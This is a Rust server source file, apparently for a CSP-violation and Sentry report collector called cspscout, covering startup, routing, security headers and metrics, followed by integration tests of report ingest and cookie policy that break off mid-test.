mod alerts;
mod api;
mod auth;
mod blob;
mod db;
mod enrich;
mod escalation;
mod ingest;
mod jobs;
mod ownership;
mod policy;
mod risk;
mod sentry;
mod spread;
mod stream;
mod valkey;

use axum::extract::{DefaultBodyLimit, Request, State};
use axum::http::{HeaderValue, StatusCode, header};
use axum::middleware::{self, Next};
use axum::response::Response;
use axum::routing::{get, post};
use axum::{Json, Router};
use redis::aio::ConnectionManager;
use serde_json::{Value, json};
use sqlx::PgPool;
use std::net::SocketAddr;
use std::sync::Arc;
use std::sync::atomic::Ordering::Relaxed;
use std::time::Duration;
use tracing_subscriber::EnvFilter;

#[cfg(target_env = "musl")]
#[global_allocator]
static GLOBAL: mimalloc::MiMalloc = mimalloc::MiMalloc;

#[derive(Clone)]
pub struct AppState {
    pub db: PgPool,
    pub valkey: ConnectionManager,
    pub ingest: Arc<ingest::Ingest>,
    pub sentry: Arc<sentry::Stats>,
    /// Queue of the Sentry error pipeline (#18).
    pub errors: sentry::pipeline::Queue,
    /// Queue of the Sentry log pipeline (#19).
    pub logs: sentry::pipeline::Queue,
    /// Queue of Sentry transactions and spans (#21).
    pub spans: sentry::pipeline::Queue,
    /// Queues of Sentry sessions and user feedback (#20).
    pub sessions: sentry::pipeline::Queue,
    pub feedback: sentry::pipeline::Queue,
    /// Large binaries: source maps, feedback screenshots (ADR 0012).
    pub blobs: blob::Blobs,
    pub live: stream::Live,
    pub alerts: Arc<alerts::Config>,
    /// `__Host-` cookie with Secure (default). Set COOKIE_SECURE=false only for plain-http test setups.
    pub cookie_secure: bool,
}

#[tokio::main]
async fn main() {
    let filter = EnvFilter::try_from_env("LOG_LEVEL").unwrap_or_else(|_| EnvFilter::new("info"));
    let json = std::env::var("LOG_FORMAT").is_ok_and(|f| f == "json");
    let logger = tracing_subscriber::fmt().with_env_filter(filter);
    if json {
        logger.json().init()
    } else {
        logger.init()
    }

    let addr = std::env::var("BIND_ADDR").unwrap_or_else(|_| "0.0.0.0:8080".into());
    let valkey_url =
        std::env::var("VALKEY_URL").unwrap_or_else(|_| "redis://127.0.0.1:6379".into());
    let cookie_secure = !std::env::var("COOKIE_SECURE").is_ok_and(|v| v == "false");
    tracing::info!(
        version = env!("CARGO_PKG_VERSION"),
        "cspscout backend starting"
    );

    // Startup waits for DB and Valkey; a stop signal must still end it promptly.
    let (db, valkey) = tokio::select! {
        deps = async { tokio::join!(db::connect(), valkey::connect(&valkey_url)) } => deps,
        _ = shutdown() => return,
    };
    let secret = db::secret(&db, "reporter_secret")
        .await
        .expect("reporter secret");
    let user_secret = db::secret(&db, "user_secret").await.expect("user secret");
    db::ensure_default_project(&db)
        .await
        .expect("default project");
    db::ensure_ui_project(&db).await.expect("ui project");
    auth::bootstrap_root(&db, auth::dev_root_login(&addr))
        .await
        .expect("root user");

    let (ingest, rx) = ingest::Ingest::new(secret, ingest::Config::from_env());
    *ingest.noise_hosts.write().unwrap() = api::admin::load_settings(&db)
        .await
        .expect("settings")
        .noise_hosts;
    let pool = db::writer_pool(ingest.cfg.writers as u32);
    let writers: Vec<_> = rx
        .into_iter()
        .map(|rx| {
            tokio::spawn(ingest::writer::run(
                rx,
                pool.clone(),
                valkey.clone(),
                ingest.clone(),
            ))
        })
        .collect();
    let blobs = blob::from_env();
    let sentry_cfg = sentry::pipeline::Config {
        strip_query: ingest.cfg.strip_query,
        user_secret,
    };
    let (errors, error_task) = sentry::pipeline::spawn(
        db.clone(),
        valkey.clone(),
        blobs.clone(),
        sentry_cfg.clone(),
    );
    let (logs, log_task) = sentry::logs::spawn(db.clone(), valkey.clone(), sentry_cfg.clone());
    let (spans, span_task) = sentry::spans::spawn(db.clone(), sentry_cfg.clone());
    let (sessions, session_task) =
        sentry::sessions::spawn(db.clone(), valkey.clone(), sentry_cfg.clone());
    let (feedback, feedback_task) =
        sentry::feedback::spawn(db.clone(), valkey.clone(), blobs.clone(), sentry_cfg);
    jobs::spawn(db.clone(), blobs.clone(), ingest.clone());
    let alerts = Arc::new(alerts::Config::from_env());
    alerts::dispatch::spawn(db.clone(), alerts.clone());
    escalation::spawn(db.clone());
    let live = stream::spawn_fanout(valkey_url);

    let listener = tokio::net::TcpListener::bind(&addr)
        .await
        .expect("bind BIND_ADDR");
    tracing::info!(%addr, "listening");
    let state = AppState {
        db,
        valkey,
        ingest,
        sentry: Arc::default(),
        errors,
        logs,
        spans,
        sessions,
        feedback,
        blobs,
        live,
        alerts,
        cookie_secure,
    };
    axum::serve(
        listener,
        app(state).into_make_service_with_connect_info::<SocketAddr>(),
    )
    .with_graceful_shutdown(shutdown())
    .await
    .expect("server error");
    // The router (and with it the queue senders) is gone: the writers store what is left and end.
    if tokio::time::timeout(
        Duration::from_secs(15),
        futures_util::future::join_all(writers.into_iter().chain([
            error_task,
            log_task,
            span_task,
            session_task,
            feedback_task,
        ])),
    )
    .await
    .is_err()
    {
        tracing::error!("ingest queue not written within 15 s, reports lost");
    }
}

fn app(state: AppState) -> Router {
    Router::new()
        .route("/api/health", get(health))
        .route("/api/ready", get(ready))
        .merge(api::routes())
        .layer(middleware::map_response(api_headers))
        .route(
            "/r/{key}",
            post(ingest::receive)
                .options(ingest::preflight)
                .layer(DefaultBodyLimit::max(ingest::BODY_LIMIT)),
        )
        // Sentry SDKs (ADR 0011): own CORS, decompression and body limit, no API headers.
        .merge(sentry::routes())
        // sentry-cli source-map uploads (ADR 0014): Bearer token, own body limit.
        .merge(sentry::upload::routes())
        // sentry-cli release commits (ADR 0033): the same tokens, scope `releases:write`.
        .merge(sentry::releases::routes())
        // Not routed by Envoy: only reachable inside the container network (Prometheus).
        .route("/metrics", get(metrics))
        .layer(middleware::from_fn(request_log))
        .with_state(state)
}

/// API answers are personal and live: never cached, never sniffed, never framed.
async fn api_headers(mut r: Response) -> Response {
    let h = r.headers_mut();
    h.insert(header::CACHE_CONTROL, HeaderValue::from_static("no-store"));
    h.insert(
        header::X_CONTENT_TYPE_OPTIONS,
        HeaderValue::from_static("nosniff"),
    );
    h.insert(header::X_FRAME_OPTIONS, HeaderValue::from_static("DENY"));
    r
}

/// Logs slow and failing API calls. Report intake (/r/) logs its own failures, throttled:
/// under overload a line per refused report would drown the log (and the key is in the path).
async fn request_log(req: Request, next: Next) -> Response {
    let (method, path) = (req.method().clone(), req.uri().path().to_owned());
    if path.starts_with("/r/") {
        return next.run(req).await;
    }
    let started = std::time::Instant::now();
    let r = next.run(req).await;
    let took = started.elapsed();
    if r.status().is_server_error()
        || (took > Duration::from_millis(500) && !path.starts_with("/api/stream"))
    {
        tracing::warn!(%method, %path, status = r.status().as_u16(), took_ms = took.as_millis() as u64, "slow or failed request");
    }
    r
}

/// Liveness: the process answers.
async fn health() -> Json<Value> {
    Json(json!({ "status": "ok", "version": env!("CARGO_PKG_VERSION") }))
}

/// Readiness: database and Valkey answer within 2 s. Details go to the log, not the response.
async fn ready(State(s): State<AppState>) -> (StatusCode, Json<Value>) {
    let limit = Duration::from_secs(2);
    let db = match tokio::time::timeout(limit, sqlx::query("SELECT 1").execute(&s.db)).await {
        Ok(Ok(_)) => true,
        Ok(Err(e)) => fail("database", &e),
        Err(e) => fail("database", &e),
    };
    let mut conn = s.valkey.clone();
    let ping = redis::cmd("PING");
    let valkey = match tokio::time::timeout(limit, ping.query_async::<String>(&mut conn)).await {
        Ok(Ok(_)) => true,
        Ok(Err(e)) => fail("valkey", &e),
        Err(e) => fail("valkey", &e),
    };
    let word = |ok: bool| if ok { "ok" } else { "error" };
    let code = if db && valkey {
        StatusCode::OK
    } else {
        StatusCode::SERVICE_UNAVAILABLE
    };
    (
        code,
        Json(json!({ "database": word(db), "valkey": word(valkey) })),
    )
}

fn fail(what: &str, e: &dyn std::fmt::Display) -> bool {
    tracing::warn!(error = %e, "readiness: {what} check failed");
    false
}

/// Prometheus text format.
async fn metrics(State(s): State<AppState>) -> ([(header::HeaderName, &'static str); 1], String) {
    let st = &s.ingest.stats;
    let c = |name: &str, help: &str, v: u64| {
        format!("# HELP {name} {help}\n# TYPE {name} counter\n{name} {v}\n")
    };
    let mut out = String::new();
    out += &c(
        "cspscout_reports_accepted_total",
        "Reports queued for writing",
        st.accepted.load(Relaxed),
    );
    out += &c(
        "cspscout_reports_written_total",
        "Reports stored",
        st.written.load(Relaxed),
    );
    out += &c(
        "cspscout_reports_dropped_total",
        "Reports lost: queue full or refused by the database",
        st.dropped.load(Relaxed),
    );
    out += "# HELP cspscout_requests_rejected_total Report requests refused\n# TYPE cspscout_requests_rejected_total counter\n";
    for (reason, v) in [
        ("key", &st.rejected_key),
        ("rate", &st.rejected_rate),
        ("body", &st.rejected_body),
        ("host", &st.rejected_host),
    ] {
        out += &format!(
            "cspscout_requests_rejected_total{{reason=\"{reason}\"}} {}\n",
            v.load(Relaxed)
        );
    }
    out += &c(
        "cspscout_write_errors_total",
        "Failed batch writes",
        st.write_errors.load(Relaxed),
    );
    out += &c(
        "cspscout_flushes_total",
        "Batches written",
        st.flushes.load(Relaxed),
    );
    out += &format!(
        "# HELP cspscout_flush_seconds_total Time spent writing batches\n# TYPE cspscout_flush_seconds_total counter\ncspscout_flush_seconds_total {:.6}\n",
        st.flush_micros.load(Relaxed) as f64 / 1e6
    );
    out += "# HELP cspscout_sentry_items_total Sentry envelope items received, by data category\n# TYPE cspscout_sentry_items_total counter\n";
    for (category, v) in s.sentry.items.lock().unwrap().iter() {
        out += &format!("cspscout_sentry_items_total{{category=\"{category}\"}} {v}\n");
    }
    out += "# HELP cspscout_sentry_client_discarded_total Items the SDKs dropped, from their client reports\n# TYPE cspscout_sentry_client_discarded_total counter\n";
    for ((reason, category), v) in s.sentry.discarded.lock().unwrap().iter() {
        out += &format!(
            "cspscout_sentry_client_discarded_total{{reason=\"{reason}\",category=\"{category}\"}} {v}\n"
        );
    }
    let ev = &s.errors.stats;
    out += &c(
        "cspscout_sentry_events_accepted_total",
        "Sentry error events queued for processing",
        ev.accepted.load(Relaxed),
    );
    out += &c(
        "cspscout_sentry_events_written_total",
        "Sentry error events stored",
        ev.written.load(Relaxed),
    );
    out += &c(
        "cspscout_sentry_events_dropped_total",
        "Sentry error events lost: queue full, too large, invalid or refused by the database",
        ev.dropped.load(Relaxed),
    );
    out += &c(
        "cspscout_sentry_event_write_errors_total",
        "Failed Sentry event batch writes",
        ev.write_errors.load(Relaxed),
    );
    out += &format!(
        "# HELP cspscout_sentry_event_queue_depth Sentry error events waiting for processing\n# TYPE cspscout_sentry_event_queue_depth gauge\ncspscout_sentry_event_queue_depth {}\n",
        s.errors.depth()
    );
    let lg = &s.logs.stats;
    out += &c(
        "cspscout_sentry_log_items_accepted_total",
        "Sentry log envelope items queued for processing",
        lg.accepted.load(Relaxed),
    );
    out += &c(
        "cspscout_sentry_logs_written_total",
        "Sentry logs stored",
        lg.written.load(Relaxed),
    );
    out += &c(
        "cspscout_sentry_log_items_dropped_total",
        "Sentry log envelope items lost: queue full, too large, invalid or refused by the database",
        lg.dropped.load(Relaxed),
    );
    out += &c(
        "cspscout_sentry_log_write_errors_total",
        "Failed Sentry log batch writes",
        lg.write_errors.load(Relaxed),
    );
    out += &format!(
        "# HELP cspscout_sentry_log_queue_depth Sentry log items waiting for processing\n# TYPE cspscout_sentry_log_queue_depth gauge\ncspscout_sentry_log_queue_depth {}\n",
        s.logs.depth()
    );
    for (family, q) in [
        ("span", &s.spans),
        ("session", &s.sessions),
        ("feedback", &s.feedback),
    ] {
        let st = &q.stats;
        out += &c(
            &format!("cspscout_sentry_{family}_items_accepted_total"),
            &format!("Sentry {family} items queued for processing"),
            st.accepted.load(Relaxed),
        );
        out += &c(
            &format!("cspscout_sentry_{family}_items_written_total"),
            &format!("Sentry {family} items stored"),
            st.written.load(Relaxed),
        );
        out += &c(
            &format!("cspscout_sentry_{family}_items_dropped_total"),
            &format!(
                "Sentry {family} items lost: queue full, too large, invalid or refused by the database"
            ),
            st.dropped.load(Relaxed),
        );
        out += &c(
            &format!("cspscout_sentry_{family}_write_errors_total"),
            &format!("Failed Sentry {family} batch writes"),
            st.write_errors.load(Relaxed),
        );
        out += &format!(
            "# HELP cspscout_sentry_{family}_queue_depth Sentry {family} items waiting for processing\n# TYPE cspscout_sentry_{family}_queue_depth gauge\ncspscout_sentry_{family}_queue_depth {}\n",
            q.depth()
        );
    }
    out += &format!(
        "# HELP cspscout_queue_depth Reports waiting for the writer\n# TYPE cspscout_queue_depth gauge\ncspscout_queue_depth {}\n",
        s.ingest.queue_depth()
    );
    ([(header::CONTENT_TYPE, "text/plain; version=0.0.4")], out)
}

/// Runs `f` until it succeeds, backing off from 0.5 s to 10 s between tries.
pub async fn retry<T, E, F, Fut>(what: &str, mut f: F) -> T
where
    E: std::fmt::Display,
    F: FnMut() -> Fut,
    Fut: Future<Output = Result<T, E>>,
{
    let mut delay = Duration::from_millis(500);
    loop {
        match f().await {
            Ok(v) => return v,
            Err(e) => {
                tracing::warn!(error = %e, retry_in = ?delay, "{what} not reachable yet");
                tokio::time::sleep(delay).await;
                delay = (delay * 2).min(Duration::from_secs(10));
            }
        }
    }
}

async fn shutdown() {
    let ctrl_c = async {
        tokio::signal::ctrl_c().await.ok();
    };
    #[cfg(unix)]
    let term = async {
        tokio::signal::unix::signal(tokio::signal::unix::SignalKind::terminate())
            .expect("SIGTERM handler")
            .recv()
            .await;
    };
    #[cfg(not(unix))]
    let term = std::future::pending::<()>();
    tokio::select! { _ = ctrl_c => {}, _ = term => {} }
    tracing::info!("shutting down");
}

/// Integration tests: need PostgreSQL (PG* variables) and Valkey (VALKEY_URL).
/// Run with `cargo test -- --include-ignored` (see `just test-db`).
#[cfg(test)]
mod tests {
    use super::*;
    use futures_util::StreamExt;
    use ingest::writer::CHANNEL;
    use sqlx::postgres::PgPoolOptions;
    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    async fn deps() -> (PgPool, ConnectionManager) {
        let url = std::env::var("VALKEY_URL").expect("VALKEY_URL");
        tokio::time::timeout(Duration::from_secs(30), async {
            tokio::join!(db::connect(), valkey::connect(&url))
        })
        .await
        .expect("DB/Valkey not reachable within 30 s")
    }

    fn state(
        db: PgPool,
        valkey: ConnectionManager,
    ) -> (AppState, tokio::sync::mpsc::Receiver<ingest::Violation>) {
        let cfg = ingest::Config {
            strip_query: true,
            ip_limit: 10_000,
            key_limit: 10_000,
            sentry_limit: 10_000,
            writers: 1,
        };
        let (ingest, mut rx) = ingest::Ingest::new(b"test-secret".to_vec(), cfg);
        let rx = rx.pop().unwrap();
        let (live, _) = tokio::sync::broadcast::channel(16);
        let blobs: blob::Blobs = Arc::new(object_store::memory::InMemory::new());
        let (errors, _) = sentry::pipeline::spawn(
            db.clone(),
            valkey.clone(),
            blobs.clone(),
            sentry::pipeline::Config {
                strip_query: true,
                user_secret: b"test-user-secret".to_vec(),
            },
        );
        let cfg = sentry::pipeline::Config {
            strip_query: true,
            user_secret: b"test-user-secret".to_vec(),
        };
        let (logs, _) = sentry::logs::spawn(db.clone(), valkey.clone(), cfg.clone());
        let (spans, _) = sentry::spans::spawn(db.clone(), cfg.clone());
        let (sessions, _) = sentry::sessions::spawn(db.clone(), valkey.clone(), cfg.clone());
        let (feedback, _) = sentry::feedback::spawn(db.clone(), valkey.clone(), blobs.clone(), cfg);
        (
            AppState {
                db,
                valkey,
                ingest,
                sentry: Arc::default(),
                errors,
                logs,
                spans,
                sessions,
                feedback,
                blobs,
                live,
                alerts: Arc::new(alerts::Config::new(
                    Some([9; 32]),
                    Some("https://scout.test".into()),
                    30,
                )),
                // Production cookie settings: the tests send raw headers, so no cookie jar drops Secure.
                cookie_secure: true,
            },
            rx,
        )
    }

    async fn spawn(state: AppState) -> SocketAddr {
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        let svc = app(state).into_make_service_with_connect_info::<SocketAddr>();
        tokio::spawn(async move { axum::serve(listener, svc).await.unwrap() });
        addr
    }

    struct Resp {
        status: u16,
        head: String,
        body: String,
    }

    impl Resp {
        fn json(&self) -> Value {
            serde_json::from_str(&self.body).unwrap_or_else(|e| panic!("{e}: {}", self.body))
        }
        fn cookie(&self) -> String {
            let line = self
                .head
                .lines()
                .find(|l| l.to_ascii_lowercase().starts_with("set-cookie:"))
                .expect("set-cookie");
            line.split_once(':')
                .unwrap()
                .1
                .trim()
                .split(';')
                .next()
                .unwrap()
                .to_owned()
        }
    }

    /// Cookie policy for every response: `__Host-Http-` name, Secure, HttpOnly, Path=/, no Domain,
    /// SameSite set and not None. No allowlist: the app sets no other cookie.
    fn cookie_policy(head: &str) -> Result<(), String> {
        for line in head.lines() {
            let Some((k, v)) = line.split_once(':') else {
                continue;
            };
            if !k.eq_ignore_ascii_case("set-cookie") {
                continue;
            }
            let mut parts = v.split(';').map(str::trim);
            let name = parts.next().and_then(|c| c.split('=').next()).unwrap_or("");
            let attrs: Vec<String> = parts.map(|a| a.to_ascii_lowercase()).collect();
            let has = |a: &str| attrs.iter().any(|x| x == a);
            let why = if !name.starts_with("__Host-Http-") {
                "name without __Host-Http- prefix"
            } else if !has("secure") {
                "no Secure"
            } else if !has("httponly") {
                "no HttpOnly"
            } else if !has("path=/") {
                "no Path=/"
            } else if attrs.iter().any(|a| a.starts_with("domain")) {
                "Domain set"
            } else if !attrs.iter().any(|a| a.starts_with("samesite=")) || has("samesite=none") {
                "SameSite missing or None"
            } else {
                continue;
            };
            return Err(format!("{why}: {}", v.trim()));
        }
        Ok(())
    }

    #[test]
    fn cookie_policy_rejects_weak_cookies() {
        let ok = "Set-Cookie: __Host-Http-session=a; Path=/; HttpOnly; SameSite=Strict; Secure";
        assert_eq!(cookie_policy(ok), Ok(()));
        for bad in [
            "Set-Cookie: __Host-Http-session=a; Path=/; HttpOnly; SameSite=Strict",
            "Set-Cookie: __Host-Http-session=a; Path=/; HttpOnly; SameSite=Strict; Secure; Domain=example.com",
            "Set-Cookie: session=a; Path=/; HttpOnly; SameSite=Strict; Secure",
            "set-cookie: __Host-Http-session=a; Path=/; SameSite=Strict; Secure",
            "Set-Cookie: __Host-Http-session=a; Path=/; HttpOnly; Secure",
            "Set-Cookie: __Host-Http-session=a; Path=/; HttpOnly; SameSite=None; Secure",
        ] {
            assert!(cookie_policy(bad).is_err(), "{bad}");
        }
    }

    async fn send(
        addr: SocketAddr,
        method: &str,
        path: &str,
        headers: &[(&str, &str)],
        body: &[u8],
    ) -> Resp {
        let mut s = tokio::net::TcpStream::connect(addr).await.unwrap();
        let mut head = format!(
            "{method} {path} HTTP/1.1\r\nHost: x\r\nConnection: close\r\nContent-Length: {}\r\n",
            body.len()
        );
        if !headers
            .iter()
            .any(|(k, _)| k.eq_ignore_ascii_case("content-type"))
        {
            head += "Content-Type: application/json\r\n";
        }
        if !headers
            .iter()
            .any(|(k, _)| k.eq_ignore_ascii_case("user-agent"))
        {
            head += "User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0\r\n";
        }
        for (k, v) in headers {
            head += &format!("{k}: {v}\r\n");
        }
        head += "\r\n";
        s.write_all(head.as_bytes()).await.unwrap();
        s.write_all(body).await.unwrap();
        let mut buf = String::new();
        s.read_to_string(&mut buf).await.unwrap();
        let (head, body) = buf.split_once("\r\n\r\n").unwrap_or((&buf, ""));
        let status = head
            .split_whitespace()
            .nth(1)
            .and_then(|c| c.parse().ok())
            .unwrap_or(0);
        if let Err(e) = cookie_policy(head) {
            panic!("{method} {path}: {e}");
        }
        Resp {
            status,
            head: head.to_owned(),
            body: body.to_owned(),
        }
    }

    async fn api(addr: SocketAddr, method: &str, path: &str, cookie: &str, body: Value) -> Resp {
        let b = if body.is_null() {
            vec![]
        } else {
            body.to_string().into_bytes()
        };
        send(addr, method, path, &[("Cookie", cookie)], &b).await
    }

    async fn new_project(db: &PgPool) -> (i64, String) {
        let slug = format!("it-{}", ingest::random_token(10).to_lowercase());
        let project: i64 =
            sqlx::query_scalar("INSERT INTO projects (slug, name) VALUES ($1, 'IT') RETURNING id")
                .bind(&slug)
                .fetch_one(db)
                .await
                .unwrap();
        let key = ingest::random_token(32);
        sqlx::query("INSERT INTO ingest_keys (project_id, key) VALUES ($1, $2)")
            .bind(project)
            .bind(&key)
            .execute(db)
            .await
            .unwrap();
        (project, key)
    }

    async fn new_user(db: &PgPool, role: &str, must_change: bool) -> (String, String) {
        let name = format!("u-{}", ingest::random_token(8).to_lowercase());
        let password = format!("Pw-{}", ingest::random_token(20));
        sqlx::query("INSERT INTO users (username, password_hash, role, must_change_password) VALUES ($1, $2, $3, $4)")
            .bind(&name)
            .bind(auth::hash_password(password.clone()).await)
            .bind(role)
            .bind(must_change)
            .execute(db)
            .await
            .unwrap();
        (name, password)
    }

    async fn login(addr: SocketAddr, user: &str, password: &str) -> Resp {
        let body = json!({ "username": user, "password": password }).to_string();
        send(addr, "POST", "/api/auth/login", &[], body.as_bytes()).await
    }

    async fn wait_for(db: &PgPool, sql: &'static str, project: i64, want: i64) -> i64 {
        let mut got = 0;
        for _ in 0..50 {
            got = sqlx::query_scalar::<_, i64>(sql)
                .bind(project)
                .fetch_one(db)
                .await
                .unwrap();
            if got == want {
                break;
            }
            tokio::time::sleep(Duration::from_millis(100)).await;
        }
        got
    }

    /// `just dev-backend`: root / root on every start, even after the password was changed.
    #[tokio::test]
    #[ignore = "needs PostgreSQL and Valkey"]
    async fn dev_root_login_resets_root() {
        let (db, valkey) = deps().await;
        sqlx::query("UPDATE users SET password_hash = 'x', must_change_password = true, disabled_at = now() WHERE username = 'root'")
            .execute(&db)
            .await
            .unwrap();
        auth::bootstrap_root(&db, true).await.unwrap();
        let (st, _rx) = state(db.clone(), valkey);
        let addr = spawn(st).await;
        let r = login(addr, "root", "root").await;
        assert_eq!(r.status, 200, "{}", r.body);
        assert_eq!(r.json()["must_change_password"], false, "{}", r.body);
    }

    #[tokio::test]
    #[ignore = "needs PostgreSQL and Valkey"]
    async fn health_and_ready_ok() {
        let (db, valkey) = deps().await;
        let addr = spawn(state(db, valkey).0).await;
        assert_eq!(send(addr, "GET", "/api/health", &[], b"").await.status, 200);
        let ready = send(addr, "GET", "/api/ready", &[], b"").await;
        assert_eq!(ready.status, 200, "{}", ready.body);
        assert!(ready.body.contains(r#""database":"ok""#), "{}", ready.body);
        let metrics = send(addr, "GET", "/metrics", &[], b"").await;
        assert!(
            metrics.body.contains("cspscout_queue_depth 0"),
            "{}",
            metrics.body
        );
    }

    #[tokio::test]
    #[ignore = "needs Valkey"]
    async fn ready_reports_unreachable_database() {
        let url = std::env::var("VALKEY_URL").expect("VALKEY_URL");
        let opts = "postgres://x:x@127.0.0.1:1/x".parse().unwrap();
        let db = PgPoolOptions::new()
            .acquire_timeout(Duration::from_millis(500))
            .connect_lazy_with(opts);
        let addr = spawn(state(db, valkey::connect(&url).await).0).await;
        let ready = send(addr, "GET", "/api/ready", &[], b"").await;
        assert_eq!(ready.status, 503);
        assert!(
            ready.body.contains(r#""database":"error""#) && ready.body.contains(r#""valkey":"ok""#)
        );
    }

    /// Fixtures in, rows and a live message out: the whole ingest path on a real database.
    #[tokio::test]
    #[ignore = "needs PostgreSQL and Valkey"]
    async fn ingest_end_to_end() {
        let (db, valkey) = deps().await;
        let (project, key) = new_project(&db).await;
        let client = redis::Client::open(std::env::var("VALKEY_URL").unwrap()).unwrap();
        let mut pubsub = client.get_async_pubsub().await.unwrap();
        pubsub.subscribe(CHANNEL).await.unwrap();

        let (st, rx) = state(db.clone(), valkey.clone());
        let writer = tokio::spawn(ingest::writer::run(
            rx,
            db.clone(),
            valkey,
            st.ingest.clone(),
        ));
        let addr = spawn(st).await;
        let path = format!("/r/{key}?env=prod&release=1.4.2&team=shop");
        let lang = ("Accept-Language", "de-CH,de;q=0.9");

        let fixtures: [(&str, &[u8]); 7] = [
            (
                "application/csp-report",
                include_bytes!("../tests/fixtures/chrome-legacy-host.json"),
            ),
            (
                "application/csp-report",
                include_bytes!("../tests/fixtures/chrome-legacy-inline.json"),
            ),
            (
                "application/csp-report",
                include_bytes!("../tests/fixtures/chrome-legacy-inline.json"),
            ),
            (
                "application/csp-report",
                include_bytes!("../tests/fixtures/firefox-legacy.json"),
            ),
            (
                "application/csp-report",
                include_bytes!("../tests/fixtures/firefox-extension.json"),
            ),
            (
                "application/json",
                include_bytes!("../tests/fixtures/safari-legacy.json"),
            ),
            (
                "application/reports+json",
                include_bytes!("../tests/fixtures/chrome-reports-api.json"),
            ),
        ];
        for (ctype, body) in fixtures {
            let r = send(addr, "POST", &path, &[("Content-Type", ctype), lang], body).await;
            assert_eq!(r.status, 204, "{}", r.body);
            assert!(
                r.head
                    .to_ascii_lowercase()
                    .contains("access-control-allow-origin: *"),
                "{}",
                r.head
            );
        }
        let pre = send(addr, "OPTIONS", &path, &[], b"").await;
        assert!(
            pre.status == 204 && pre.head.contains("POST"),
            "{}",
            pre.head
        );
        assert_eq!(
            send(
                addr,
                "POST",
                "/r/AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA",
                &[],
                b"[]"
            )
            .await
            .status,
            404
        );
        assert_eq!(send(addr, "POST", &path, &[], b"{nope").await.status, 400);
        assert_eq!(
            send(
                addr,
                "POST",
                &path,
                &[],
                &vec![b' '; ingest::BODY_LIMIT + 1]
            )
            .await
            .status,
            413
        );

        // Other tests publish on the same channel: wait for the summary that names this project.
        let mut messages = pubsub.on_message();
        let ours = async {
            while let Some(m) = messages.next().await {
                let summary: Value =
                    serde_json::from_str(&m.get_payload::<String>().unwrap()).unwrap();
                if summary["reports"][project.to_string()]
                    .as_u64()
                    .is_some_and(|n| n >= 1)
                {
                    return;
                }
            }
        };
        tokio::time::timeout(Duration::from_secs(5), ours)
            .await
            .expect("no live message within 5 s");
        drop(messages);

        // 8 reports: 7 requests, one with two CSP violations (plus one ignored deprecation report).
        assert_eq!(
            wait_for(
                &db,
                "SELECT count(*) FROM reports WHERE project_id = $1",
                project,
                8
            )
            .await,
            8
        );
        let one = |sql: &'static str| {
            let db = db.clone();
            async move {
                sqlx::query_scalar::<_, i64>(sql)
                    .bind(project)
                    .fetch_one(&db)
                    .await
                    .unwrap()
            }
        };
        assert_eq!(
            one("SELECT count(*) FROM issues WHERE project_id = $1").await,
            7
        );
        assert_eq!(
            one("SELECT count(*) FROM reports WHERE project_id = $1 AND issue_id IS NULL").await,
            0
        );
        assert_eq!(
            one("SELECT max(report_count) FROM issues WHERE project_id = $1").await,
            2
        );
        assert_eq!(
            one("SELECT sum(report_count)::bigint FROM rollup_minute WHERE project_id = $1").await,
            8
        );
        assert_eq!(one("SELECT sum(report_count)::bigint FROM rollup_hour WHERE project_id = $1 AND env = 'prod'").await, 8);
        assert_eq!(
            one("SELECT count(*) FROM reports WHERE project_id = $1 AND is_noise").await,
            1
        );
        assert_eq!(
            one("SELECT count(*) FROM reports WHERE project_id = $1 AND reporter IS NULL").await,
            0
        );
        assert_eq!(
            one("SELECT count(*) FROM policies WHERE project_id = $1").await,
            1
        );
        assert_eq!(
            one("SELECT count(*) FROM reports WHERE project_id = $1 AND raw::text LIKE '%s3cret%'")
                .await,
            0
        );
        // Sender metadata: report-uri tags, language, device, version, report age.
        assert_eq!(
            one("SELECT count(*) FROM reports WHERE project_id = $1 AND env = 'prod' AND release = '1.4.2'
                 AND tags->>'team' = 'shop' AND language = 'de-CH' AND device = 'desktop' AND browser_version <> ''").await,
            8
        );
        assert_eq!(
            one("SELECT count(*) FROM reports WHERE project_id = $1 AND age_ms = 120").await,
            1
        );
        assert_eq!(
            one("SELECT count(*) FROM dim_values WHERE project_id = $1 AND field = 'blocked_host' AND value = 'evil.example.net'").await,
            1
        );
        assert_eq!(
            one("SELECT count(*) FROM dim_values WHERE project_id = $1 AND field = 'release'")
                .await,
            1
        );

        // A resolved issue that fires again becomes a regression.
        sqlx::query("UPDATE issues SET status = 'resolved' WHERE project_id = $1 AND blocked_host = 'evil.example.net'")
            .bind(project)
            .execute(&db)
            .await
            .unwrap();
        let again = send(
            addr,
            "POST",
            &path,
            &[("Content-Type", "application/csp-report")],
            include_bytes!("../tests/fixtures/chrome-legacy-host.json"),
        )
        .await;
        assert_eq!(again.status, 204);
        let regressed = wait_for(
            &db,
            "SELECT count(*) FROM issues WHERE project_id = $1 AND status = 'regressed' AND regressed_at IS NOT NULL",
            project,
            1,
        )
        .await;
        assert_eq!(regressed, 1);

        writer.abort();
        sqlx::query("DELETE FROM projects WHERE id = $1")
            .bind(project)
            .execute(&db)
            .await
            .unwrap();
    }

    /// #13: integrity, COEP, COOP and Permissions-Policy reports become issues of their own
    /// type, and reports and issues can be filtered by it. Unknown types are ignored.
    #[tokio::test]
    #[ignore = "needs PostgreSQL and Valkey"]
    async fn report_types_end_to_end() {
        let (db, valkey) = deps().await;
        let (project, key) = new_project(&db).await;
        let (st, rx) = state(db.clone(), valkey.clone());
        let writer = tokio::spawn(ingest::writer::run(
            rx,
            db.clone(),
            valkey,
            st.ingest.clone(),
        ));
        let addr = spawn(st).await;
        let path = format!("/r/{key}");
        let ctype = ("Content-Type", "application/reports+json");
        for body in [
            &include_bytes!("../tests/fixtures/reporting-api-mixed.json")[..],
            include_bytes!("../tests/fixtures/integrity-violation.json"),
        ] {
            let r = send(addr, "POST", &path, &[ctype], body).await;
            assert_eq!(r.status, 204, "{}", r.body);
        }
        // 5 known reports in the mixed batch (5 others ignored) and one integrity report.
        assert_eq!(
            wait_for(
                &db,
                "SELECT count(*) FROM reports WHERE project_id = $1",
                project,
                6
            )
            .await,
            6
        );
        let by_type: Vec<(String, i64)> = sqlx::query_as(
            "SELECT report_type, count(*) FROM issues WHERE project_id = $1 GROUP BY 1 ORDER BY 1",
        )
        .bind(project)
        .fetch_all(&db)
        .await
